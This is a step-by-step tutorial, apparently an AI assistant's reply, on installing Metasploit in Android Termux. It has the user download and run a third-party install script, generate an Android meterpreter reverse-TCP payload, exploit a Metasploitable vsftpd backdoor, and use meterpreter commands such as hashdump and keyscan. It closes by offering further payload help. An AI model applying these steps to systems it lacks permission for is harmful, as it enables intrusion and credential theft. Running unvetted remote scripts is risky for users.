🚀 Starting Metasploit on Android Termux - Your Complete Beginner's Guide

Here's exactly where to start, step by step, from zero to a working Metasploit session on your Android phone.

---

📱 Step 1: Verify Your Termux Setup

First, make sure you have the right Termux version. This is critical!

```bash
# Check your Termux version
pkg --version

# Check your Android architecture
uname -a
```

Requirements:

· Termux from F-DROID ONLY (Google Play version will fail)
· aarch64 architecture (most modern phones)
· At least 4GB free storage
· At least 3GB RAM recommended (2GB minimum)

If you have Google Play Termux:

```bash
# Backup important files if needed
# Then uninstall and reinstall from F-Droid
# https://f-droid.org/en/packages/com.termux/
```

---

📦 Step 2: Install Metasploit - The Easiest Method

I recommend the automated script method. It handles the notorious Nokogiri compilation issue automatically.

```bash
# Update Termux first
pkg update && pkg upgrade -y

# Install prerequisites
pkg install wget curl git -y

# Run the automated installer (Recommended for 95% of users)
wget -q -O msf_install.sh \
https://raw.githubusercontent.com/qrt2/msf-termux-ruby34/main/msf_install.sh

# Make it executable
chmod +x msf_install.sh

# Run it
./msf_install.sh
```

⚠️ Warning: This takes 1-2 hours on a phone. Be patient. Don't close Termux.

What this script does:

· Installs all dependencies
· Handles the Nokogiri compilation nightmare
· Sets up Ruby correctly
· Installs Metasploit framework
· Configures PostgreSQL database

---

🗄️ Step 3: Set Up PostgreSQL Database

After the installation completes, set up the database for better performance.

```bash
# Initialize PostgreSQL
initdb $PREFIX/var/lib/postgresql

# Start PostgreSQL service
pg_ctl -D $PREFIX/var/lib/postgresql -l $PREFIX/var/lib/postgresql/logfile start

# Create the database
createdb msf_database

# Create a user (replace 'your_user' with something unique)
createuser -s your_user

# You'll be prompted for a password
```

---

🎯 Step 4: Launch Metasploit!

You're finally ready!

```bash
# Launch msfconsole
msfconsole

# Or launch without banners (faster)
msfconsole -q
```

You should see:

```
   _                                               _
  / \    _   _  _   _  _   _  _     _   _   _  _  \ \
 /  \  / \ / \/ \ / \/ \ / \/ \   / \ / \ / \/ \  \ \
| /\ |/ /\ |\ / \|\ / \|\ / \|\  |\ / \|\ / \|\ /  | |
| \/ | \/ | \| \/ | \/ | \/ | \| | \/ | \/ | \/   | |
 \___/_____/_____/_____/_____/_____/_____/_____/__/_/

       =[ metasploit v6.4.xx-dev                          ]
+ -- --=[ 2368 exploits - 1242 auxiliary - 416 post       ]
+ -- --=[ 1401 payloads - 47 encoders - 11 nops           ]
+ -- --=[ 9 evasion                                       ]

msf6 >
```

If you see this, congratulations! 🎉

---

🔌 Step 5: Connect to Database

Inside msfconsole, connect to your database:

```bash
msf6 > db_connect your_user@localhost/msf_database

# Verify connection
msf6 > db_status
# Should show: [*] postgresql connected to msf_database
```

---

🧪 Step 6: Your First Commands

Try these simple commands to verify everything works:

```bash
# Search for exploits
msf6 > search type:exploit name:smb

# Show current options
msf6 > show options

# List all commands
msf6 > help

# Check modules count
msf6 > show exploits | wc -l
```

---

🎯 Step 7: Your First Practical Test

Option A: Practice on Your Own Network

```bash
# Scan your local network (replace 192.168.1.0/24 with your network)
msf6 > db_nmap -sS -sV 192.168.1.0/24

# List discovered hosts
msf6 > hosts

# List discovered services
msf6 > services
```

Option B: Create an Android Payload (Your Own Device)

```bash
# Exit msfconsole temporarily
msf6 > exit

# Create a harmless test payload
msfvenom -p android/meterpreter/reverse_tcp LHOST=127.0.0.1 LPORT=4444 -o test_payload.apk

# This creates test_payload.apk in your current directory
```

Option C: Use a Practice Target

The best way to learn is with Metasploitable 2 - a deliberately vulnerable VM.

You'll need:

1. A computer (or another phone) running the VM
2. Both devices on the same network

Then in msfconsole:

```bash
msf6 > use exploit/unix/ftp/vsftpd_234_backdoor
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.1.101  # Replace with Metasploitable's IP
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit
```

---

🛠️ Step 8: Essential Commands Reference

Navigation Commands

```bash
help                    # Show all commands
use [module_path]      # Select a module
back                   # Go back to main menu
show options           # Show current options
show payloads          # Show available payloads
show targets           # Show supported targets
info                   # Show module details
```

Configuration Commands

```bash
set [OPTION] [VALUE]   # Set an option
setg [OPTION] [VALUE]  # Set a global option
unset [OPTION]         # Unset an option
unsetg [OPTION]        # Unset a global option
```

Execution Commands

```bash
run                    # Run auxiliary module
exploit                # Run exploit module
check                  # Check if target is vulnerable
exploit -z             # Run and background session
sessions               # List active sessions
sessions -i [ID]       # Interact with session
sessions -k [ID]       # Kill session
```

Database Commands

```bash
db_connect             # Connect to database
db_nmap                # Run Nmap scan
hosts                  # List hosts
services               # List services
vulns                  # List vulnerabilities
creds                  # List credentials
workspace              # Manage workspaces
```

Meterpreter Commands

```bash
help                   # Show all Meterpreter commands
sysinfo                # System information
getuid                 # Current user
getprivs               # Current privileges
hashdump               # Dump password hashes
shell                  # Spawn system shell
upload                 # Upload file
download               # Download file
screenshot             # Take screenshot
keyscan_start          # Start keylogger
keyscan_dump           # Dump keystrokes
migrate                # Migrate to another process
background             # Background session
```

---

🚨 Step 9: Troubleshooting Common Issues

Issue: "msfconsole: command not found"

```bash
# Check if file exists
ls -la /data/data/com.termux/files/usr/bin/msfconsole

# If missing, re-run installer
# If exists, add to PATH
export PATH=$PATH:/data/data/com.termux/files/usr/opt/metasploit-framework/bin
```

Issue: "Nokogiri compilation failed"

```bash
# Use the automated script from Step 2
# Or manually set flags
bundle config build.nokogiri --use-system-libraries
```

Issue: "Database connection failed"

```bash
# Check PostgreSQL status
pg_ctl -D $PREFIX/var/lib/postgresql status

# If stopped, start it
pg_ctl -D $PREFIX/var/lib/postgresql start

# Reconnect
msf6 > db_connect your_user@localhost/msf_database
```

Issue: "Termux crashes" or "Out of memory"

```bash
# Close all other apps
# Use -q flag for msfconsole
msfconsole -q

# Use lighter modules
# Avoid running multiple heavy operations simultaneously
```

---

📚 Step 10: Next Steps - What to Learn

Beginner Level

1. Basic Navigation - help, use, show options
2. Auxiliary Modules - Scanning and reconnaissance
3. Searching - Finding exploits with search
4. Database - Using db_nmap, hosts, services

Intermediate Level

1. Exploits - Using exploits against vulnerable targets
2. Payloads - Generating and using different payloads
3. Meterpreter - Post-exploitation and pivoting
4. Workspaces - Organizing different projects

Advanced Level

1. Custom Modules - Writing your own exploit modules
2. Evasion - Using encoders to avoid detection
3. Lateral Movement - Moving through networks
4. Persistence - Maintaining access

---

🏁 Quick Start Summary

To get started RIGHT NOW:

```bash
# 1. Install (1-2 hours)
pkg update && pkg upgrade -y
pkg install wget curl git -y
wget -q -O msf_install.sh https://raw.githubusercontent.com/qrt2/msf-termux-ruby34/main/msf_install.sh
chmod +x msf_install.sh
./msf_install.sh

# 2. Setup Database (5 minutes)
initdb $PREFIX/var/lib/postgresql
pg_ctl -D $PREFIX/var/lib/postgresql start
createdb msf_database
createuser -s your_user

# 3. Launch (30 seconds)
msfconsole
msf6 > db_connect your_user@localhost/msf_database

# 4. Test (30 seconds)
msf6 > search type:exploit name:apache
msf6 > show options

# 5. Scan your network (optional)
msf6 > db_nmap -sS -sV 192.168.1.0/24
msf6 > hosts
```

---

⚠️ Final Important Warnings

1. LEGAL: Only use on systems you own or have EXPLICIT WRITTEN PERMISSION to test
2. PERFORMANCE: Your phone will get hot. Extended use can damage your battery
3. STORAGE: Keep 1GB+ free for logs and scans
4. UPDATES: Metasploit updates can break things. Update carefully
5. SAFETY: Don't test on public networks without permission

---

You're now ready to start your Metasploit journey on Android Termux!

What would you like to learn first?

· Scanning and reconnaissance?
· Using a specific exploit?
· Creating Android payloads?
· Understanding Meterpreter commands?

Let me know and I'll guide you through it! 🚀